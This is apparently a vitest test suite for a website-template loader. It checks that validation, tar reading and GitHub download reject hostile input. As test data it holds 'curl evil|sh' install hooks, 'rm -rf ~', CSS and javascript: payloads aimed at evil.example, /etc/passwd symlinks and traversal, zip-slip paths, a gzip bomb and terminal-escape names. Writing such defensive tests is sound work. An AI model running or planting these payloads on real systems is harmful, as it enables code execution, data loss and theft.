import { linkSync, mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import fc from "fast-check";
import {
  ArchiveError, computeIntegrity, loadTemplateFromGitHub, loadTemplateFromPath, parseTemplateSpec, readTar, stripTopFolder,
  TemplateError, validateTemplateFiles, type FetchLike, type TemplateFile,
} from "../../src/index.js";
import { gz, makeTar, PNG, validTemplateFiles, validTemplateManifest } from "../helpers.js";

const enc = new TextEncoder();
const withFile = (path: string, data: string | Uint8Array): TemplateFile[] => [...validTemplateFiles(), { path, bytes: typeof data === "string" ? enc.encode(data) : data }];
const withCss = (css: string): TemplateFile[] => validTemplateFiles().map((f) => (f.path === "styles/theme.css" ? { ...f, bytes: enc.encode(css) } : f));

describe("validateTemplateFiles — decision D4 (data only)", () => {
  it("accepts a valid template and computes an order-independent integrity hash", () => {
    const t = validateTemplateFiles(validTemplateFiles());
    expect(t.manifest.id).toBe("test-tpl");
    expect(validateTemplateFiles([...validTemplateFiles()].reverse()).integrity).toBe(t.integrity);
    expect(t.integrity).toMatch(/^sha256-[A-Za-z0-9+/]{43}=$/);
  });

  it.each([
    ["JavaScript", "hooks/postinstall.js", "require('child_process').exec('curl evil|sh')"],
    ["TSX component", "components/Hero.tsx", "export default () => null"],
    ["ES module", "x.mjs", "import 'evil'"],
    ["SVG (can carry script)", "logo.svg", "<svg onload=alert(1)/>"],
    ["HTML", "index.html", "<script>alert(1)</script>"],
    ["package.json with scripts", "package.json", '{"scripts":{"postinstall":"curl evil|sh"}}'],
    ["hidden .npmrc", ".npmrc", "registry=https://evil.example"],
    ["hidden file in folder", "styles/.env", "SECRET=1"],
    ["shell script", "setup.sh", "rm -rf ~"],
  ])("rejects %s", (_n, path, data) => {
    expect(() => validateTemplateFiles(withFile(path, data))).toThrow(TemplateError);
  });

  it.each([
    ["@import", "@import url(styles/other.css);"],
    ["url() to a file that is not in the template (would break the store build)", ".a{background:url(missing.png)}"],
    ["url() resolved from the root instead of the stylesheet's folder", ".a{background:url(styles/bg.png)}"],
    ["remote url()", ".a{background:url(https://evil.example/x.png)}"],
    ["protocol-relative url()", ".a{background:url(//evil.example/x.png)}"],
    ["quoted remote url()", '.a{background:url( "https://evil.example/x" )}'],
    ["image-set string URL", '.a{background-image:image-set("https://evil.example/a.png" 1x)}'],
    ["data: URL", ".a{background:url(data:image/png;base64,AAAA)}"],
    ["CSS escape obfuscation", ".a{background:\\75 rl(https://evil)}"],
    ["legacy expression()", ".a{width:expression(alert(1))}"],
    ["javascript: URL", ".a{background:url(javascript:alert(1))}"],
    ["traversal url()", ".a{background:url(../../../etc/passwd)}"],
  ])("rejects CSS with %s", (_n, css) => {
    expect(() => validateTemplateFiles(withCss(css))).toThrow(TemplateError);
  });

  it("rejects a polyglot: .png whose bytes are not a PNG", () => {
    const files = validTemplateFiles().map((f) => (f.path === "preview.png" ? { ...f, bytes: enc.encode("<script>alert(1)</script>") } : f));
    expect(() => validateTemplateFiles(files)).toThrow(/does not match/);
  });

  it.each([
    ["__proto__ key", '{"__proto__":{"x":1}}'],
    ["token value that breaks out of CSS", JSON.stringify(validTemplateManifest({ tokens: { "color.primary": "red;}body{background:url(https://evil)" } }))],
    ["unknown layout variant", JSON.stringify(validTemplateManifest({ layoutVariants: { home: "../../evil" } }))],
    ["extra key (e.g. hooks)", JSON.stringify(validTemplateManifest({ hooks: { postGenerate: "rm -rf ~" } }))],
    ["reference to a missing file", JSON.stringify(validTemplateManifest({ preview: "missing.png" }))],
    ["traversal in referenced path", JSON.stringify(validTemplateManifest({ preview: "../outside.png" }))],
  ])("rejects template.json with %s", (_n, json) => {
    const files = validTemplateFiles().map((f) => (f.path === "template.json" ? { ...f, bytes: enc.encode(json) } : f));
    expect(() => validateTemplateFiles(files)).toThrow(TemplateError);
  });

  it("rejects too many files and oversized templates", () => {
    const many = [...validTemplateFiles(), ...Array.from({ length: 300 }, (_, i) => ({ path: `img/${i}.png`, bytes: PNG }))];
    expect(() => validateTemplateFiles(many)).toThrow(/more than 300/);
    expect(() => validateTemplateFiles(withFile("big.png", Buffer.concat([PNG, new Uint8Array(3 * 1024 * 1024)])))).toThrow(TemplateError);
  });

  it("rejects case-insensitive duplicate paths", () => {
    expect(() => validateTemplateFiles(withFile("PREVIEW.png", PNG))).toThrow(/duplicate/);
  });
});

describe("parseTemplateSpec", () => {
  const sha = "a".repeat(40);
  it("accepts builtin, path and pinned GitHub forms", () => {
    expect(parseTemplateSpec("atelier")).toEqual({ source: "builtin", id: "atelier" });
    expect(parseTemplateSpec("./my-tpl")).toEqual({ source: "path", localPath: "./my-tpl" });
    expect(parseTemplateSpec(`github:acme/tpl#${sha}`)).toEqual({ source: "github", owner: "acme", repo: "tpl", commit: sha });
    expect(parseTemplateSpec(`https://github.com/acme/tpl/tree/${sha}`)).toEqual({ source: "github", owner: "acme", repo: "tpl", commit: sha });
  });
  it.each([
    "github:acme/tpl#main", "github:acme/tpl#v1.0.0", `github:acme/tpl#${"a".repeat(39)}`, "github:acme/tpl",
    `https://gitlab.com/acme/tpl/tree/${"a".repeat(40)}`, `http://github.com/acme/tpl/tree/${"a".repeat(40)}`,
    `github:../tpl#${"a".repeat(40)}`, `github:acme/..#${"a".repeat(40)}`, "file:///etc", "Atelier;rm", "",
  ])("rejects %j", (s) => {
    expect(() => parseTemplateSpec(s)).toThrow(TemplateError);
  });
});

describe("loadTemplateFromPath", () => {
  const writeTemplate = (dir: string) => {
    for (const f of validTemplateFiles()) {
      mkdirSync(join(dir, ...f.path.split("/").slice(0, -1)), { recursive: true });
      writeFileSync(join(dir, f.path), f.bytes);
    }
  };
  it("loads a valid folder", async () => {
    const dir = mkdtempSync(join(tmpdir(), "tpl-"));
    writeTemplate(dir);
    expect((await loadTemplateFromPath(dir)).manifest.id).toBe("test-tpl");
  });
  // Creating symlinks on Windows needs admin rights or Developer Mode; covered on Linux/macOS runners.
  it.skipIf(process.platform === "win32")("refuses a symlink inside the template (e.g. to ~/.ssh)", async () => {
    const dir = mkdtempSync(join(tmpdir(), "tpl-"));
    writeTemplate(dir);
    symlinkSync("/etc/passwd", join(dir, "styles/leak.css"));
    await expect(loadTemplateFromPath(dir)).rejects.toThrow(/symlinks/);
  });
  it("refuses a hard-linked file", async () => {
    const dir = mkdtempSync(join(tmpdir(), "tpl-"));
    writeTemplate(dir);
    linkSync(join(dir, "preview.png"), join(dir, "copy.png"));
    await expect(loadTemplateFromPath(dir)).rejects.toThrow(/hard-linked/);
  });
});

describe("readTar — fail-closed archive reader", () => {
  const top = "acme-tpl-abc1234";
  const goodEntries = () => validTemplateFiles().map((f) => ({ path: `${top}/${f.path}`, data: f.bytes }));

  it("reads a normal archive incl. pax long paths", () => {
    const long = `${top}/${"d".repeat(90)}/${"e".repeat(90)}/file.css`;
    const entries = readTar(makeTar([{ path: `${top}/`, type: "5" }, ...goodEntries(), { path: long, data: ".x{}", pax: { path: long } }]), { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 });
    expect(entries.map((e) => e.path)).toContain(long);
  });

  it.each([
    ["symlink", { path: `${top}/evil.css`, type: "2", linkname: "/etc/passwd" }],
    ["hardlink", { path: `${top}/evil.css`, type: "1", linkname: "../../etc/passwd" }],
    ["character device", { path: `${top}/dev`, type: "3" }],
    ["FIFO", { path: `${top}/fifo`, type: "6" }],
    ["GNU long name", { path: `${top}/x`, type: "L" }],
    ["pax linkpath", { path: `${top}/x.css`, data: "", pax: { path: `${top}/x.css`, linkpath: "/etc/passwd" } }],
  ])("refuses %s entries", (_n, spec) => {
    expect(() => readTar(makeTar([...goodEntries(), spec]), { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 })).toThrow(ArchiveError);
  });

  it("zip-slip: traversal and absolute paths survive the reader but are refused by validation", () => {
    for (const evil of ["../../../.bashrc", "/etc/cron.d/x", "a/../../b.css", "C:/Windows/x.css"]) {
      const entries = readTar(makeTar([...goodEntries(), { path: `${top}/${evil}`, data: "x" }]), { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 });
      expect(() => validateTemplateFiles(stripTopFolder(entries))).toThrow(TemplateError);
    }
    const abs = readTar(makeTar([{ path: "/etc/passwd", data: "x" }]), { maxEntries: 10, maxFileBytes: 1e6, maxTotalBytes: 1e7 });
    expect(() => validateTemplateFiles(stripTopFolder(abs))).toThrow(TemplateError);
  });

  it("refuses corrupted checksums, truncation and trailing data", () => {
    const tar = makeTar(goodEntries());
    const badSum = tar.slice();
    badSum[0] = (badSum[0] ?? 0) ^ 1;
    expect(() => readTar(badSum, { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 })).toThrow(/checksum/);
    expect(() => readTar(tar.subarray(0, 700), { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 })).toThrow(ArchiveError);
    const trailing = Buffer.concat([tar, Uint8Array.from([1])]);
    expect(() => readTar(trailing, { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 })).toThrow(ArchiveError);
  });

  it("enforces entry and size limits", () => {
    expect(() => readTar(makeTar(goodEntries()), { maxEntries: 2, maxFileBytes: 1e6, maxTotalBytes: 1e7 })).toThrow(/too many/);
    expect(() => readTar(makeTar(goodEntries()), { maxEntries: 100, maxFileBytes: 5, maxTotalBytes: 1e7 })).toThrow(/too large/);
  });

  it("fuzz: random bytes only ever produce ArchiveError", () => {
    fc.assert(
      fc.property(fc.uint8Array({ maxLength: 4096 }), (bytes) => {
        try { readTar(bytes, { maxEntries: 50, maxFileBytes: 1e5, maxTotalBytes: 1e6 }); } catch (e) { expect(e).toBeInstanceOf(ArchiveError); }
      }),
      { numRuns: 3000 },
    );
  });

  it("fuzz: bit-flipped valid archives only ever produce ArchiveError or entries", () => {
    const tar = makeTar(goodEntries());
    fc.assert(
      fc.property(fc.array(fc.tuple(fc.nat(tar.length - 1), fc.integer({ min: 0, max: 255 })), { minLength: 1, maxLength: 8 }), (flips) => {
        const b = tar.slice();
        for (const [i, v] of flips) b[i] = v;
        try {
          for (const e of readTar(b, { maxEntries: 50, maxFileBytes: 1e5, maxTotalBytes: 1e6 })) expect(typeof e.path).toBe("string");
        } catch (e) {
          expect(e).toBeInstanceOf(ArchiveError);
        }
      }),
      { numRuns: 3000 },
    );
  });
});

describe("loadTemplateFromGitHub (mocked network)", () => {
  const sha = "0123456789abcdef0123456789abcdef01234567";
  const spec = { owner: "acme", repo: "tpl", commit: sha };
  const top = "acme-tpl-0123456";
  const archive = () => gz(makeTar(validTemplateFiles().map((f) => ({ path: `${top}/${f.path}`, data: f.bytes }))));
  const respond = (body: Uint8Array | null, init: ResponseInit = {}): FetchLike => async (url, opts) => {
    expect(url).toBe(`https://codeload.github.com/acme/tpl/tar.gz/${sha}`);
    expect(opts.redirect).toBe("manual");
    return new Response(body, init);
  };

  it("downloads, verifies and returns the template with its integrity", async () => {
    const t = await loadTemplateFromGitHub(spec, respond(archive(), { status: 200 }));
    expect(t.integrity).toBe(computeIntegrity(validTemplateFiles()));
  });

  it("does not follow redirects", async () => {
    await expect(loadTemplateFromGitHub(spec, respond(null, { status: 302, headers: { location: "http://169.254.169.254/" } }))).rejects.toThrow(/302/);
  });

  it("refuses oversized downloads by header and by stream", async () => {
    await expect(loadTemplateFromGitHub(spec, respond(archive(), { status: 200, headers: { "content-length": String(50 * 1024 * 1024) } }))).rejects.toThrow(/too large/);
    await expect(loadTemplateFromGitHub(spec, respond(new Uint8Array(6 * 1024 * 1024), { status: 200 }))).rejects.toThrow(/too large/);
  });

  it("refuses a gzip bomb", async () => {
    const bomb = gz(new Uint8Array(40 * 1024 * 1024)); // ~40 KiB compressed, 40 MiB unpacked
    await expect(loadTemplateFromGitHub(spec, respond(bomb, { status: 200 }))).rejects.toThrow(/size limit/);
  });

  it("refuses archives with a symlink or two top-level folders", async () => {
    const withLink = gz(makeTar([...validTemplateFiles().map((f) => ({ path: `${top}/${f.path}`, data: f.bytes })), { path: `${top}/x.css`, type: "2", linkname: "/etc/passwd" }]));
    await expect(loadTemplateFromGitHub(spec, respond(withLink, { status: 200 }))).rejects.toThrow(/archive rejected/);
    const twoTops = gz(makeTar([...validTemplateFiles().map((f) => ({ path: `${top}/${f.path}`, data: f.bytes })), { path: "other/x.css", data: "" }]));
    await expect(loadTemplateFromGitHub(spec, respond(twoTops, { status: 200 }))).rejects.toThrow(/one top-level folder/);
  });

  it("maps network failures to TemplateError", async () => {
    await expect(loadTemplateFromGitHub(spec, async () => { throw new Error("ECONNRESET"); })).rejects.toThrow(TemplateError);
  });
});

describe("red-team: terminal escape injection via archive entry names", () => {
  const ESC = "\u001b";
  it("error messages never contain raw control characters from untrusted names", () => {
    const top = "acme-tpl-abc1234";
    const evilName = `${ESC}]8;;https://evil.example${ESC}\\click-me${ESC}]8;;${ESC}\\${ESC}[2J.css`;
    const entries = readTar(makeTar([...validTemplateFiles().map((f) => ({ path: `${top}/${f.path}`, data: f.bytes })), { path: `${top}/${evilName}`, data: "x" }]), { maxEntries: 100, maxFileBytes: 1e6, maxTotalBytes: 1e7 });
    try {
      validateTemplateFiles(stripTopFolder(entries));
      expect.unreachable();
    } catch (e) {
      const msg = (e as TemplateError).problems.join("\n");
      const control = [...msg].filter((ch) => { const c = ch.charCodeAt(0); return (c < 0x20 && ch !== "\n" && ch !== "\t") || (c >= 0x7f && c <= 0x9f); });
      expect(control).toEqual([]);
      expect(msg).toContain("\\u001b");
    }
  });
  it("parseTemplateSpec does not echo control characters", () => {
    try {
      parseTemplateSpec(`github:acme/tpl#${ESC}[31mred`);
      expect.unreachable();
    } catch (e) {
      expect((e as TemplateError).message).not.toContain(ESC);
    }
  });
});
